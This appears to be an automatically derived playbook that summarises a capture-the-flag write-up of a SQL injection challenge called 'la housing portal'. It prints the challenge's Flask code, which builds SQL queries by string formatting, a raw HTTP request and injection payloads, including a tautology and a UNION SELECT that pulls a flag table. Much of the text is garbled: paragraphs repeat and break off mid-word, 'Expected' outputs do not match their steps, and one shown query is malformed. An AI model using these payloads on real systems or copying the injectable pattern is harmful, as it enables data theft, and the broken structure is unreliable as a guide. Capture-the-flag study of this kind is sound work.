# la housing portal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9211E26D14042C08`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2024/web/la-housing-portal/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/la-housing-portal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** LA CTF 2024
**Difficulty:** 

## Description

Solved by: @f0o_f0o 344 solves / 265 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Solved by: @f0o_f0o 344 solves / 265 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for la housing portal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, python, file, dig

## Phases

### enumeration: Enumeration

Index page: In here, we can submit a form that gets a match with other people: Burp Suite HTTP history: When we click the "Get Matches!" button, it'll send a POST request to /submit with parameter name name, guests, neatness, sleep, and awake. There's not much we can do in here. Let's dig through this web application's source code! In this challenge, we can download a file: After reading a little bit of the source code, we have the following findings: serv_zip/app.py, POST method route /: When l

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/la-housing-portal)-[2024.02.19|10:51:55(HKT)]
└> file serv.zip
serv.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/la-housing-portal)-[2024.02.19|10:51:57(HKT)]
└> unzip serv.zip
Archive:  serv.zip
   creating: serv_zip/
  inflating: serv_zip/data.sql
  inflating: serv_zip/Dockerfile
   creating: serv_zip/static/
  inflating: serv_zip/static/weewoo.gif
  inflating: serv_zip/app.py
   creating: serv_zip/templates/
  inflating: serv_zip/templates/index.html
  inflating: serv_zip/templates/results.html
  inflating: serv_zip/templates/hacker.html
  inflating: serv_zip/data.sqlite
```

**Expected:** import sqlite3
from flask import Flask, render_template, request

app = Flask(__name__)
[...]
@app.route("/submit", methods=["POST"])
def search_roommates():
    data = request.form.copy()

    if len(data) > 6:
        return "Invalid form data", 422
    
    
    for k, v in list(data.items()):
        if v == 'na':
            data.pop(k)
        if (len(k) > 10 or len(v) > 50) and k != "name":
            return "Invalid form data", 422
        if "--" in k or "--" in v or "/*" in k or "/*" in v:
            return render_template("hacker.html")
        
    name = data.pop("name")

    
    roommates = get_matching_roommates(data)
    return render_template("results.html", users = roommates, name=name)

def get_matching_roommates(prefs: dict[str, str]):
    if len(prefs) == 0:
        return []
    query = """
    select * from users where {} LIMIT 25;
    """.format(
        " AND ".join(["{} = '{}'".format(k, v) for k, v in prefs.items()])
    )
    print(query)
    conn = sqlit
...
[...]
CREATE TABLE flag (
flag text
);
INSERT INTO flag VALUES("<REDACTED_FLAG>");
[...]
...
[...]
for k, v in list(data.items()):
    if v == 'na':
        data.pop(k)
    if (len(k) > 10 or le

### enumeration: Enumeration (command 2)

Index page: In here, we can submit a form that gets a match with other people: Burp Suite HTTP history: When we click the "Get Matches!" button, it'll send a POST request to /submit with parameter name name, guests, neatness, sleep, and awake. There's not much we can do in here. Let's dig through this web application's source code! In this challenge, we can download a file: After reading a little bit of the source code, we have the following findings: serv_zip/app.py, POST method route /: When l

Documented artifact:
select * from users where {} LIMIT 25 WHERE name = 'siunam' AND guests = 'No guests at all' AND neatness = 'Messy is ok' AND sleep = '2am-4am' AND awake = 'noon-2pm';

**Expected:** import sqlite3
from flask import Flask, render_template, request

app = Flask(__name__)
[...]
@app.route("/submit", methods=["POST"])
def search_roommates():
    data = request.form.copy()

    if len(data) > 6:
        return "Invalid form data", 422
    
    
    for k, v in list(data.items()):
        if v == 'na':
            data.pop(k)
        if (len(k) > 10 or len(v) > 50) and k != "name":
            return "Invalid form data", 422
        if "--" in k or "--" in v or "/*" in k or "/*" in v:
            return render_template("hacker.html")
        
    name = data.pop("name")

    
    roommates = get_matching_roommates(data)
    return render_template("results.html", users = roommates, name=name)

def get_matching_roommates(prefs: dict[str, str]):
    if len(prefs) == 0:
        return []
    query = """
    select * from users where {} LIMIT 25;
    """.format(
        " AND ".join(["{} = '{}'".format(k, v) for k, v in prefs.items()])
    )
    print(query)
    conn = sqlit
...
[...]
CREATE TABLE flag (
flag text
);
INSERT INTO flag VALUES("<REDACTED_FLAG>");
[...]
...
[...]
for k, v in list(data.items()):
    if v == 'na':
        data.pop(k)
    if (len(k) > 10 or le

### exploitation: Exploitation

To do so, we first test the SQL injection vulnerability by using a single quote (') in one of those parameters: As expected, it respond us with HTTP status 500 Internal Server Error, which means it's really vulnerable to SQL injection. Then, to overcome the comment filter, we can just leave the single quote open, like this: Nice! It doesn't respond HTTP status 500 Internal Server Error, and we got all the matches! However, in order to get the flag from table flag, we need to leverage something e

Documented artifact:
POST /submit HTTP/2
Host: la-housing.chall.lac.tf
Content-Type: application/x-www-form-urlencoded

name=siunam&guests=No+guests+at+all&neatness=Messy+is+ok&sleep=2am-4am&awake='

**Expected:** [...]
CREATE TABLE IF NOT EXISTS "users"
(
    id       integer not null
        constraint users_pk
            primary key autoincrement,
    name     TEXT,
    guests   TEXT,
    neatness text,
    sleep    TEXT    not null,
    awake    text
);
[...]

### exploitation: Exploitation (command 2)

To do so, we first test the SQL injection vulnerability by using a single quote (') in one of those parameters: As expected, it respond us with HTTP status 500 Internal Server Error, which means it's really vulnerable to SQL injection. Then, to overcome the comment filter, we can just leave the single quote open, like this: Nice! It doesn't respond HTTP status 500 Internal Server Error, and we got all the matches! However, in order to get the flag from table flag, we need to leverage something e

Documented artifact:
' OR '1'='1

**Expected:** [...]
CREATE TABLE IF NOT EXISTS "users"
(
    id       integer not null
        constraint users_pk
            primary key autoincrement,
    name     TEXT,
    guests   TEXT,
    neatness text,
    sleep    TEXT    not null,
    awake    text
);
[...]

### exploitation: Exploitation (command 3)

To do so, we first test the SQL injection vulnerability by using a single quote (') in one of those parameters: As expected, it respond us with HTTP status 500 Internal Server Error, which means it's really vulnerable to SQL injection. Then, to overcome the comment filter, we can just leave the single quote open, like this: Nice! It doesn't respond HTTP status 500 Internal Server Error, and we got all the matches! However, in order to get the flag from table flag, we need to leverage something e

Documented artifact:
' UNION SELECT NULL,NULL,NULL,NULL,NULL,flag FROM flag

**Expected:** [...]
CREATE TABLE IF NOT EXISTS "users"
(
    id       integer not null
        constraint users_pk
            primary key autoincrement,
    name     TEXT,
    guests   TEXT,
    neatness text,
    sleep    TEXT    not null,
    awake    text
);
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2024/web/la-housing-portal/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/la-housing-portal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
